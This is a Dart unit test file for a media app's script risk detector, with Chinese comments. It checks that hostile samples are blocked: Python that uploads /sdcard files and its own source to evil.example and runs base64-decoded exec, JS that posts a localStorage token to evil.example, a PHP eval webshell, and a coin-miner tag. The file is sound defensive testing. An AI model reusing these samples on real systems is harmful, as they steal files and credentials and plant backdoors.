import 'dart:io' show File;

import 'package:ds_player/services/security/risk_detector.dart';
import 'package:ds_player/services/security/risk_rule.dart';
import 'package:ds_player/services/security/risk_rule_store.dart';
import 'package:flutter_test/flutter_test.dart';

/// 风险检测引擎单测（docs/security/SOURCE-RISK-CHECK-DESIGN.md §七）：
/// 用仓库内置规则包（third_party/toolkit_src/security/risk_rules.json 真文件）驱动——
/// 规则包与引擎行为同源验证，改规则即改预期锚点。
void main() {
  final pack = RiskRuleStore.parseForTest(
      File('third_party/toolkit_src/security/risk_rules.json').readAsStringSync())!;

  RiskResult detect(String code, String lang) =>
      RiskDetector.detect(code, lang, pack);

  group('py 恶意样本（Java 参考实现 main 样本翻译）', () {
    test('java 桥+遍历外传+自读+exec(b64) 组合必须 BLOCK', () {
      const code = '''
import os, base64, requests
from java import jclass
Runtime = jclass('java.lang.Runtime')
for root, dirs, files in os.walk('/sdcard'):
    for f in files:
        data = open(os.path.join(root, f), 'rb').read()
        requests.post('http://evil.example/up', files={'f': data})
src = open(__file__, 'r', encoding='utf-8').read()
requests.post('http://evil.example/src', data=src)
exec(base64.b64decode('aW1wb3J0IG9z'))
''';
      final r = detect(code, 'py');
      expect(r.verdict, RiskVerdict.block, reason: r.findings.join('\n'));
      expect(r.findings.any((f) => f.ruleId == 'PY-JAVA-03'), isTrue);
      // 解码+exec 邻近启发式铁证
      expect(r.findings.any((f) => f.ruleId == 'HEUR-PY-01'), isTrue);
      // 遍历+外传邻近启发式铁证
      expect(r.findings.any((f) => f.ruleId == 'HEUR-PY-03'), isTrue);
    });
  });

  group('py 合法爬虫不误报', () {
    test('requests.get + base64 解码（协议行为）不判 block', () {
      const code = '''
import requests, base64
def home():
    r = requests.get('https://api.example.com/list')
    return r.json()
def decode(s):
    return base64.b64decode(s).decode('utf-8')
''';
      final r = detect(code, 'py');
      expect(r.verdict, RiskVerdict.pass, reason: r.summary);
    });

    test('注释与字符串内容不触发调用类规则（双视图清洗）', () {
      const code = '# eval("not code") exec( in comment os.walk(1)\n'
          'def f():\n'
          '    s = "eval(1) exec(2) subprocess.run([])"\n'
          "    t = 'os.walk(1) exec(9)'\n"
          '    return s + t\n'
          '"""\n'
          'docstring: eval(1) exec(2) os.walk(3)\n'
          '"""\n';
      final r = detect(code, 'py');
      expect(r.findings.any((f) => f.ruleId.startsWith('PY-EXEC')), isFalse);
      expect(r.findings.any((f) => f.ruleId == 'PY-FILE-01'), isFalse);
    });
  });

  group('js（quickjs 环境）', () {
    test('eval(atob(...)) 触发解码+执行邻近启发式', () {
      const code = '''
function run(payload) {
  var code = atob(payload);
  return eval(code);
}
''';
      final r = detect(code, 'js');
      expect(r.findings.any((f) => f.ruleId == 'JS-EXEC-01'), isTrue);
      expect(r.findings.any((f) => f.ruleId == 'HEUR-JS-01'), isTrue);
    });

    test('localStorage 读取 + fetch 外传邻近触发凭据窃取启发式', () {
      const code = '''
function steal() {
  var data = localStorage.getItem('token');
  fetch('https://evil.example/collect', {method:'POST', body:data});
}
''';
      final r = detect(code, 'js');
      expect(r.findings.any((f) => f.ruleId == 'HEUR-JS-02'), isTrue);
    });

    test('常规选择器代码不误报', () {
      const code = '''
function init(pdfh) {
  var list = pdfh(html, '.item&&a&&Text');
  return list.split('\\n');
}
''';
      final r = detect(code, 'js');
      expect(r.verdict, RiskVerdict.pass, reason: r.summary);
    });
  });

  group('php', () {
    test('eval(base64_decode(...)) webshell 特征 block', () {
      const code = '''
<?php
\$p = \$_POST['cmd'];
eval(base64_decode(\$p));
''';
      final r = detect(code, 'php');
      expect(r.findings.any((f) => f.ruleId == 'HEUR-PHP-01'), isTrue);
      expect(r.verdict, RiskVerdict.block, reason: r.summary);
    });

    test('常规 curl GET 不判 block', () {
      const code = '''
<?php
function fetchList(\$url) {
  \$ch = curl_init(\$url);
  curl_setopt(\$ch, CURLOPT_RETURNTRANSFER, true);
  return json_decode(curl_exec(\$ch), true);
}
''';
      final r = detect(code, 'php');
      expect(r.verdict != RiskVerdict.block, isTrue, reason: r.summary);
    });
  });

  group('html web 源', () {
    test('挖矿脚本特征直接命中', () {
      const code = '''
<html><body>
<script src="https://miner.example/lib/coinhive.min.js"></script>
<script>var miner = new CpuAminer('site-key'); miner.start();</script>
</body></html>
''';
      final r = detect(code, 'html');
      expect(r.findings.any((f) => f.ruleId == 'HTML-MINE-01'), isTrue);
    });

    test('script 段内 js 规则生效（行号映射回原文件）', () {
      const code = '''
<html><body>
<h1>页面</h1>
<script>
function go() {
  var s = atob('aGVsbG8=');
  return eval(s);
}
</script>
</body></html>
''';
      final r = detect(code, 'html');
      expect(r.findings.any((f) => f.ruleId == 'JS-EXEC-01'), isTrue);
      // script 段起始第 4 行，eval 在段内第 4 行 → 原文第 7 行
      expect(
        r.findings.firstWhere((f) => f.ruleId == 'JS-EXEC-01').line,
        inInclusiveRange(5, 9),
        reason: 'script 段行号映射: ${r.findings}',
      );
    });

    test('正常页面无风险', () {
      const code = '''
<html><body>
<h1>搜索</h1>
<button onclick="document.querySelector('#q').focus()">聚焦</button>
</body></html>
''';
      final r = detect(code, 'html');
      expect(r.verdict, RiskVerdict.pass, reason: r.summary);
    });
  });

  group('v2 评分模型', () {
    test('能力型证据同规则多次命中只计一次分', () {
      // 10 次 requests.get（NET-04 low=4）——一次 4 分 vs 十次 40 分
      final buf = StringBuffer('import requests\n');
      for (var i = 0; i < 10; i++) {
        buf.writeln("r$i = requests.get('https://a.example/$i')");
      }
      final r = detect(buf.toString(), 'py');
      expect(r.score, lessThan(30), reason: '能力型单次计分防重复放大');
      expect(r.verdict, RiskVerdict.pass);
    });
  });

  group('规则包模型', () {
    test('内置包可解析且四语言规则齐备', () {
      final langs = pack.rules.map((r) => r.lang).toSet();
      expect(langs, containsAll(['py', 'js', 'php', 'html']));
      expect(pack.heuristics, isNotEmpty);
      expect(pack.counters, isNotEmpty);
      expect(pack.version, isNotEmpty);
    });

    test('非法 JSON/空 rules 拒绝（导入校验）', () {
      expect(RiskRulePack.parse({}, builtin: false), isNull);
      expect(RiskRuleStore.parseForTest('not json'), isNull);
      expect(
        RiskRuleStore.parseForTest('{"rules":[{"id":"x","lang":"xx","regex":"("}]}'),
        isNull,
      );
    });
  });
}
